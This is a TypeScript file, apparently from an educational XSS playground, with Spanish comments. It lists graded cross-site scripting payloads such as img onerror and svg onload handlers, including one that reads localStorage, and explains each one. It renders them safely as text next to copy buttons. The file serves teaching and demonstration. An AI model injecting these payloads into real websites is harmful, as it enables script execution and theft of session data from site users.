type Payload = {
  code: string;
  description: string;
};

// De más simple a más interesante
const PAYLOADS: Payload[] = [
  {
    code: "<b>negrita</b>",
    description: "El HTML se interpreta. Todavía no es XSS, pero es el primer síntoma.",
  },
  {
    code: "<img src=x onerror=alert('XSS')>",
    description: "El clásico: la imagen falla al cargar y onerror ejecuta JavaScript.",
  },
  {
    code: "<svg onload=alert(document.domain)>",
    description: "Otra etiqueta y otro evento. El código corre en el dominio de esta página.",
  },
  {
    code: "<img src=x onerror=\"document.body.style.background='crimson'\">",
    description: "El payload puede modificar la página completa.",
  },
  {
    code: "<img src=x onerror=\"alert(localStorage.getItem('xss-playground:roomId'))\">",
    description: "Puede leer lo que la página guarda. Aquí es tu sala; en otro sitio podría ser un token de sesión.",
  },
  {
    code: "<script>alert(1)</script>",
    description: "Este no funciona: innerHTML no ejecuta etiquetas <script>. Por eso los payloads reales usan atributos como onerror.",
  },
];

async function copyToClipboard(text: string, button: HTMLButtonElement): Promise<void> {
  try {
    await navigator.clipboard.writeText(text);
    button.textContent = "Copiado";
  } catch {
    button.textContent = "No se pudo copiar";
  }
  setTimeout(() => {
    button.textContent = "Copiar";
  }, 1500);
}

// Los payloads se muestran con textContent: escritos como HTML se ejecutarían en la propia barra
export function renderPayloads(list: HTMLElement): void {
  for (const payload of PAYLOADS) {
    const code = document.createElement("code");
    code.textContent = payload.code;

    const copyBtn = document.createElement("button");
    copyBtn.type = "button";
    copyBtn.className = "copy-btn";
    copyBtn.textContent = "Copiar";
    copyBtn.addEventListener("click", () => copyToClipboard(payload.code, copyBtn));

    const description = document.createElement("p");
    description.textContent = payload.description;

    const item = document.createElement("li");
    item.className = "payload";
    item.append(code, copyBtn, description);
    list.append(item);
  }
}
